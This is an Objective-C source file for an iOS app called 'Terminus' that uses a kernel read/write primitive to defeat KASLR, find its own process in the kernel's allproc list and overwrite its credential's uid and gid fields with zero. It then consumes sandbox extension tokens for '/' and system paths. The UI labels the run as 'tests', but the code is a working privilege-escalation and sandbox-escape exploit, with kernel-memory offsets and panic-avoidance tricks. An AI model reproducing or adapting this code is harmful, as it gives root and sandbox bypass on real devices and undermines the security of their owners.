#import "krw.h"

#import <UIKit/UIKit.h>
#import <sys/sysctl.h>

// ---------------------------------------------------------------------------
// Root: patch this process's credential to uid/gid 0 and lift the sandbox.

#import "sandbox_token.h"
#import <errno.h>
#import <fcntl.h>
#import <dirent.h>
#import <string.h>
#import <unistd.h>

extern int64_t sandbox_extension_consume(const char *token);

static uint64_t RootStripPointer(uint64_t pointer)
{
    register uint64_t address __asm__("x0") = pointer;
    __asm__(".long 0xdac147e0" : "+r"(address)); // XPACD
    return address;
}

static BOOL RootRead(uint64_t address, void *out, size_t size)
{
    return krw_kreadbuf(address, out, size) == KRWStatusOK;
}

static BOOL RootReadPointer(uint64_t address, uint64_t *out)
{
    uint64_t raw = 0;
    if (!RootRead(address, &raw, sizeof raw)) return NO;
    *out = RootStripPointer(raw);
    return YES;
}

static BOOL RootWrite64(uint64_t address, uint64_t value)
{
    return krw_kwrite64_exact(address, value) == KRWStatusOK;
}

static NSString *RootHex(uint64_t value)
{
    return [NSString stringWithFormat:@"0x%016llx", value];
}


// Strategy: cred is in XNU's RO zone (zalloc_ro / ZC_READONLY) on iOS 27, so
// the ANE write carrier cannot touch it (write -> permission fault -> panic).
// This pass only exercises the sandbox-extension route: issue wide read-write
// tokens and confirm what uid 501 can reach with them.
static NSArray<NSString *> *ApplySandboxAccess(void)
{
    NSMutableArray<NSString *> *out = [NSMutableArray array];
    NSString *failure = nil;
    NSDictionary<NSString *, NSString *> *tokens = krw_sandbox_issue_tokens(
        @[@"/", @"/private/var", @"/var/db", @"/Library", @"/System/Library"],
        NULL, &failure);
    if (!tokens.count) {
        [out addObject:[NSString stringWithFormat:@"SANDBOX tokens: none (%@)",
            failure ?: @"unknown"]];
        return out;
    }
    for (NSString *path in tokens) {
        int64_t handle = sandbox_extension_consume(tokens[path].UTF8String);
        [out addObject:[NSString stringWithFormat:@"SANDBOX %@ handle=%lld",
            path, handle]];
    }

    errno = 0;
    DIR *dir = opendir("/var/db");
    int e = errno;
    int n = 0;
    if (dir) { while (readdir(dir)) n++; closedir(dir); }
    [out addObject:[NSString stringWithFormat:@"SANDBOX opendir /var/db -> %s entries=%d errno=%d",
        dir ? "ok" : "fail", n, e]];

    errno = 0;
    int fd = open("/var/db/.terminus_probe", O_WRONLY | O_CREAT | O_TRUNC, 0644);
    e = errno;
    [out addObject:[NSString stringWithFormat:@"SANDBOX write /var/db -> fd=%d errno=%d (%s)",
        fd, e, strerror(e)]];
    if (fd >= 0) close(fd);

    // A world-readable root file to prove reads work with the token.
    errno = 0;
    int rf = open("/var/db/timezone/localtime", O_RDONLY);
    e = errno;
    char b[32] = {0};
    ssize_t rn = rf >= 0 ? read(rf, b, sizeof b) : -1;
    if (rf >= 0) close(rf);
    [out addObject:[NSString stringWithFormat:
        @"SANDBOX read /var/db/timezone/localtime -> fd=%d n=%zd errno=%d", rf, rn, e]];
    return out;
}

static NSArray<NSString *> *ApplyRootCredentials(void)
{
    NSMutableArray<NSString *> *out = [NSMutableArray array];
    KRWProcessLayout layout = {0};
    if (!krw_process_layout(&layout)) {
        [out addObject:@"ROOT FAIL: patchfinder has no process layout"];
        return out;
    }
    uint64_t slide = krw_info().kernelSlide;
    [out addObject:[NSString stringWithFormat:
        @"ROOT layout allproc=%@ pidOff=0x%x procROOff=0x%x procROCredOff=0x%x "
        @"credLabelOff=0x%x labelSandboxOff=0x%x",
        RootHex(layout.allproc + slide), layout.procPidOffset,
        layout.procROOffset, layout.procROCredOffset,
        layout.credLabelOffset, layout.labelSandboxOffset]];

    uint64_t proc = 0;
    if (!RootReadPointer(layout.allproc + slide, &proc) || !proc) {
        [out addObject:@"ROOT FAIL: allproc head unreadable"];
        return out;
    }
    int32_t self = getpid();
    uint64_t selfProc = 0;
    unsigned i = 0;
    for (; proc && i < 8192; i++) {
        int32_t pid = -1;
        if (!RootRead(proc + layout.procPidOffset, &pid, sizeof pid)) break;
        if (pid == self) { selfProc = proc; break; }
        uint64_t next = 0;
        if (!RootReadPointer(proc, &next)) break;
        proc = next;
    }
    if (!selfProc) {
        [out addObject:[NSString stringWithFormat:
            @"ROOT FAIL: pid %d not on allproc", self]];
        return out;
    }
    [out addObject:[NSString stringWithFormat:
        @"ROOT proc=%@ pid=%d (allproc entry %u)",
        RootHex(selfProc), self, i]];

    uint64_t ro = 0, cred = 0;
    if (!RootReadPointer(selfProc + layout.procROOffset, &ro) || !ro ||
        !RootReadPointer(ro + layout.procROCredOffset, &cred) || !cred) {
        [out addObject:@"ROOT FAIL: proc_ro/cred unreadable"];
        return out;
    }
    [out addObject:[NSString stringWithFormat:@"ROOT cred=%@", RootHex(cred)]];

    uint8_t dump[0x100] = {0};
    if (!RootRead(cred, dump, sizeof dump)) {
        [out addObject:@"ROOT FAIL: cred dump failed"];
        return out;
    }
    NSMutableString *d = [NSMutableString stringWithString:@"ROOT cred dump:"];
    for (int k = 0; k < 16; k++) {
        uint64_t q = 0;
        memcpy(&q, dump + k * 8, 8);
        [d appendFormat:@" %llx", q];
    }
    [out addObject:d];

    uint32_t me = getuid();
    int posix = -1;
    for (int off = 0; off + 96 <= (int)sizeof dump; off += 4) {
        uint32_t u[3];
        memcpy(u, dump + off, sizeof u);
        uint16_t ng = 0;
        memcpy(&ng, dump + off + 12, sizeof ng);
        if (u[0] == me && u[1] == me && u[2] == me && ng >= 1 && ng <= 16) {
            posix = off;
            break;
        }
    }
    if (posix < 0) {
        [out addObject:[NSString stringWithFormat:
            @"ROOT FAIL: no uid triple %u in cred dump", me]];
        return out;
    }
    uint32_t rgid = 0, sgid = 0, gmuid = 0, flags = 0;
    memcpy(&rgid, dump + posix + 80, 4);
    memcpy(&sgid, dump + posix + 84, 4);
    memcpy(&gmuid, dump + posix + 88, 4);
    memcpy(&flags, dump + posix + 92, 4);
    [out addObject:[NSString stringWithFormat:
        @"ROOT posix=cred+0x%x uid=%u ruid=%u svuid=%u rgid=%u svgid=%u gmuid=%u flags=0x%x",
        posix, me, me, me, rgid, sgid, gmuid, flags]];

    uint64_t at = cred + (uint64_t)posix;
    BOOL ok = YES;
    ok = RootWrite64(at, 0) && ok;                                 // uid, ruid
    uint64_t q8 = 0;
    RootRead(at + 8, &q8, 8);
    ok = RootWrite64(at + 8, q8 & 0xffffffff00000000ULL) && ok;    // svuid, keep ngroups
    ok = RootWrite64(at + 80, 0) && ok;                            // rgid, svgid
    uint64_t q88 = 0;
    RootRead(at + 88, &q88, 8);
    ok = RootWrite64(at + 88, q88 & 0xffffffff00000000ULL) && ok;  // gmuid = 0, keep flags

    // The SMR cred hash is computed from content: a mutated cred must never
    // be unlinked (smr_shash_remove panics when the bucket does not match).
    // Bump cr_ref so this cred is never retired.
    if (posix >= 0x10) {
        uint64_t ref = 0;
        if (RootRead(cred + (uint64_t)posix - 8, &ref, 8)) {
            [out addObject:[NSString stringWithFormat:
                @"ROOT cr_ref=%@ -> %@ (kept alive)",
                RootHex(ref), RootHex(ref + 0x1000)]];
            RootWrite64(cred + (uint64_t)posix - 8, ref + 0x1000);
        }
    }
    [out addObject:[NSString stringWithFormat:
        @"ROOT writes=%s uid=%u euid=%u gid=%u egid=%u",
        ok ? "ok" : "PARTIAL", getuid(), geteuid(), getgid(), getegid()]];

    NSString *failure = nil;
    NSDictionary<NSString *, NSString *> *tokens = krw_sandbox_issue_tokens(
        @[@"/", @"/private/var"], NULL, &failure);
    if (!tokens.count) {
        [out addObject:[NSString stringWithFormat:@"ROOT sandbox tokens: none (%@)",
            failure ?: @"unknown"]];
    } else {
        for (NSString *path in tokens) {
            int64_t handle = sandbox_extension_consume(tokens[path].UTF8String);
            [out addObject:[NSString stringWithFormat:@"ROOT sandbox %@ handle=%lld",
                path, handle]];
        }
    }

    errno = 0;
    int fd = open("/var/db/.terminus_root_probe", O_WRONLY | O_CREAT | O_TRUNC, 0644);
    int e1 = errno;
    if (fd >= 0) {
        (void)write(fd, "root\n", 5);
        close(fd);
        unlink("/var/db/.terminus_root_probe");
    }
    [out addObject:[NSString stringWithFormat:
        @"ROOT write /var/db -> fd=%d errno=%d (%s)", fd, e1, strerror(e1)]];

    errno = 0;
    DIR *dir = opendir("/var/db");
    int e2 = errno;
    int n = 0;
    if (dir) { while (readdir(dir)) n++; closedir(dir); }
    [out addObject:[NSString stringWithFormat:
        @"ROOT opendir /var/db -> %s entries=%d errno=%d (%s)",
        dir ? "ok" : "fail", n, e2, strerror(e2)]];
    return out;
}


static NSString *SystemValue(const char *name)
{
    size_t size = 0;
    if (sysctlbyname(name, NULL, &size, NULL, 0) != 0 || size < 2) {
        return @"?";
    }

    NSMutableData *data = [NSMutableData dataWithLength:size];
    if (sysctlbyname(name, data.mutableBytes, &size, NULL, 0) != 0) {
        return @"?";
    }
    return [NSString stringWithUTF8String:data.bytes] ?: @"?";
}

@interface TerminusViewController : UIViewController
@property(nonatomic) UITextView *output;
@property(nonatomic) UIButton *runButton;
@property(nonatomic) NSMutableArray<NSString *> *pendingLogs;
@property(nonatomic) BOOL logFlushPending;
@property(nonatomic) BOOL running;
@property(nonatomic) BOOL autoStarted;
@end

@implementation TerminusViewController

- (NSString *)headerText
{
    return [NSString stringWithFormat:
        @"Terminus\n%@ / %@\n\nTap RUN TESTS to initialize and verify kernel I/O.\n",
        SystemValue("hw.machine"), SystemValue("kern.osversion")];
}

- (void)viewDidLoad
{
    [super viewDidLoad];
    self.view.backgroundColor = UIColor.blackColor;

    self.output = [UITextView new];
    self.output.translatesAutoresizingMaskIntoConstraints = NO;
    self.output.backgroundColor = UIColor.blackColor;
    self.output.textColor = UIColor.whiteColor;
    self.output.font = [UIFont monospacedSystemFontOfSize:12
                                                   weight:UIFontWeightRegular];
    self.output.editable = NO;
    self.output.alwaysBounceVertical = YES;
    self.output.text = self.headerText;
    self.pendingLogs = [NSMutableArray array];

    self.runButton = [UIButton buttonWithType:UIButtonTypeSystem];
    self.runButton.translatesAutoresizingMaskIntoConstraints = NO;
    self.runButton.backgroundColor = UIColor.whiteColor;
    self.runButton.tintColor = UIColor.blackColor;
    self.runButton.titleLabel.font = [UIFont monospacedSystemFontOfSize:14
                                                               weight:UIFontWeightSemibold];
    [self.runButton setTitle:@"RUN TESTS" forState:UIControlStateNormal];
    [self.runButton addTarget:self action:@selector(run)
             forControlEvents:UIControlEventTouchUpInside];

    [self.view addSubview:self.output];
    [self.view addSubview:self.runButton];
    UILayoutGuide *safe = self.view.safeAreaLayoutGuide;
    [NSLayoutConstraint activateConstraints:@[
        [self.output.topAnchor constraintEqualToAnchor:safe.topAnchor],
        [self.output.leadingAnchor constraintEqualToAnchor:safe.leadingAnchor
                                                  constant:12],
        [self.output.trailingAnchor constraintEqualToAnchor:safe.trailingAnchor
                                                   constant:-12],
        [self.output.bottomAnchor constraintEqualToAnchor:self.runButton.topAnchor],
        [self.runButton.leadingAnchor constraintEqualToAnchor:self.output.leadingAnchor],
        [self.runButton.trailingAnchor constraintEqualToAnchor:self.output.trailingAnchor],
        [self.runButton.bottomAnchor constraintEqualToAnchor:safe.bottomAnchor
                                                    constant:-10],
        [self.runButton.heightAnchor constraintEqualToConstant:44],
    ]];
}

- (void)viewDidAppear:(BOOL)animated
{
    [super viewDidAppear:animated];
    if (self.autoStarted ||
        ![NSProcessInfo.processInfo.arguments containsObject:@"--auto"]) {
        return;
    }
    self.autoStarted = YES;
    [self run];
}

- (void)appendNow:(NSString *)line
{
    self.output.text = [self.output.text stringByAppendingFormat:@"%@\n", line];
    [self.output scrollRangeToVisible:NSMakeRange(self.output.text.length, 0)];
}

- (void)flushLogs
{
    if (!self.pendingLogs.count) return;
    [self appendNow:[self.pendingLogs componentsJoinedByString:@"\n"]];
    [self.pendingLogs removeAllObjects];
}

- (void)append:(NSString *)line
{
    if (!line.length) return;
    dispatch_async(dispatch_get_main_queue(), ^{
        [self flushLogs];
        [self appendNow:line];
    });
}

- (void)appendLog:(NSString *)line
{
    if (!line.length) return;
    dispatch_async(dispatch_get_main_queue(), ^{
        [self.pendingLogs addObject:line];
        if (self.logFlushPending) return;
        self.logFlushPending = YES;
        dispatch_after(dispatch_time(DISPATCH_TIME_NOW, 250 * NSEC_PER_MSEC),
                       dispatch_get_main_queue(), ^{
            self.logFlushPending = NO;
            [self flushLogs];
        });
    });
}

- (void)appendStage:(NSString *)title
{
    [self append:[NSString stringWithFormat:@"\n== %@ ==", title]];
}

- (void)setRunTitle:(NSString *)title
{
    dispatch_async(dispatch_get_main_queue(), ^{
        [self.runButton setTitle:title forState:UIControlStateNormal];
    });
}

- (void)finish:(int)status
{
    dispatch_async(dispatch_get_main_queue(), ^{
        self.running = NO;
        self.runButton.enabled = status != KRWStatusOK;
        [self.runButton setTitle:status == KRWStatusOK ? @"PASS" : @"TRY AGAIN"
                         forState:UIControlStateNormal];
    });
}

- (void)run
{
    if (self.running) return;
    self.running = YES;
    self.runButton.enabled = NO;
    self.output.text = self.headerText;
    [self.runButton setTitle:@"INITIALIZING" forState:UIControlStateNormal];
    [self appendStage:@"1/2  Initialize"];
    [self append:@"Resolving KASLR and preparing the kernel primitive."];

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        NSArray<NSString *> *arguments = NSProcessInfo.processInfo.arguments;
        BOOL kaslrOnly = [arguments containsObject:@"--kaslr-only"];
        BOOL standardProofDuringInit =
            [arguments containsObject:@"--krw-proof"];
        BOOL bulkProofDuringInit =
            [arguments containsObject:@"--fast-bulk-rw-proof"];
        BOOL proofDuringInit = standardProofDuringInit || bulkProofDuringInit;
        krw_log_block_t logger = ^(NSString *line) {
            [self appendLog:line];
        };
        int status = krw_init(logger);

        if (status == KRWStatusSlideStaged) {
            if (kaslrOnly) {
                [self appendStage:@"PASS"];
                [self append:@"KASLR slide resolved and cached for this boot."];
                [self finish:KRWStatusOK];
                return;
            }
            [self append:@"KASLR slide cached. Continuing initialization."];
            status = krw_init(logger);
        }
        if (status != KRWStatusOK) {
            [self appendStage:@"FAIL"];
            [self append:krw_last_error() ?: @"Initialization failed."];
            [self finish:status];
            return;
        }

        NSString *machine = [SystemValue("hw.machine") lowercaseString];
        NSString *build = SystemValue("kern.osversion");
        // A zero read guard is reported only after this session has opened
        // its socket carrier and stopped ANE. Select its cleanup path from
        // that live state rather than from a fixed device name.
        KRWInfo sessionInfo = krw_info();
        BOOL stableSocket = sessionInfo.primitiveReadSize == sizeof(uint64_t) &&
            sessionInfo.sourceGuardSize == 0;
        NSString *suite = @"kernel I/O conformance";
        if (stableSocket) {
            suite = @"stable socket regression";
        } else if (bulkProofDuringInit) {
            suite = @"bulk regression";
        } else if ([machine isEqualToString:@"iphone19,4"] &&
                   [build isEqualToString:@"24A94425"]) {
            suite = @"libkrw conformance";
        }
        if (stableSocket || !proofDuringInit) {
            [self setRunTitle:@"TESTING"];
            [self appendStage:[NSString stringWithFormat:@"2/2  %@", suite]];
            [self append:stableSocket ?
                @"Checking a kernel read, write, restore, and 128 socket reads." :
                @"Verifying read, write, allocation and exact restore."];
            status = krw_run_probe();
            if (status != KRWStatusOK) {
                NSString *proofError = [krw_last_error() copy];
                if (stableSocket) {
                    int closeStatus = krw_deinit();
                    if (closeStatus != KRWStatusOK) {
                        [self append:[NSString stringWithFormat:
                            @"Cleanup failed: %@", krw_last_error()]];
                    }
                }
                [self appendStage:@"FAIL"];
                [self append:proofError ?: @"Conformance failed."];
                [self finish:status];
                return;
            }
        }

        KRWInfo info = krw_info();
        if (stableSocket) {
            status = krw_deinit();
            if (status != KRWStatusOK) {
                [self appendStage:@"FAIL"];
                [self append:[NSString stringWithFormat:
                    @"Socket cleanup failed: %@", krw_last_error()]];
                [self finish:status];
                return;
            }
        }
        [self appendStage:@"PASS"];
        [self append:[NSString stringWithFormat:@"%@ passed.", suite]];
        [self append:[NSString stringWithFormat:
            @"Kernel base: %#llx\nKernel slide: %#llx\nCapabilities: %#llx",
            info.kernelBase, info.kernelSlide, info.capabilities]];
        [self appendStage:@"3/3  sandbox"];
        for (NSString *line in ApplySandboxAccess()) [self append:line];
        [self finish:KRWStatusOK];
    });
}

@end


@interface TerminusSceneDelegate : UIResponder <UIWindowSceneDelegate>
@property(nonatomic) UIWindow *window;
@end

@implementation TerminusSceneDelegate

- (void)scene:(UIScene *)scene
    willConnectToSession:(UISceneSession *)session
                 options:(UISceneConnectionOptions *)options
{
    (void)session;
    (void)options;
    if (![scene isKindOfClass:UIWindowScene.class]) return;

    self.window = [[UIWindow alloc] initWithWindowScene:(UIWindowScene *)scene];
    self.window.rootViewController = [TerminusViewController new];
    [self.window makeKeyAndVisible];
}

@end


@interface TerminusAppDelegate : UIResponder <UIApplicationDelegate>
@end

@implementation TerminusAppDelegate

- (BOOL)application:(UIApplication *)application
    didFinishLaunchingWithOptions:(NSDictionary *)options
{
    (void)options;
    application.idleTimerDisabled = YES;
    return YES;
}

@end


int main(int argc, char *argv[])
{
    @autoreleasepool {
        return UIApplicationMain(argc, argv, nil,
            NSStringFromClass(TerminusAppDelegate.class));
    }
}
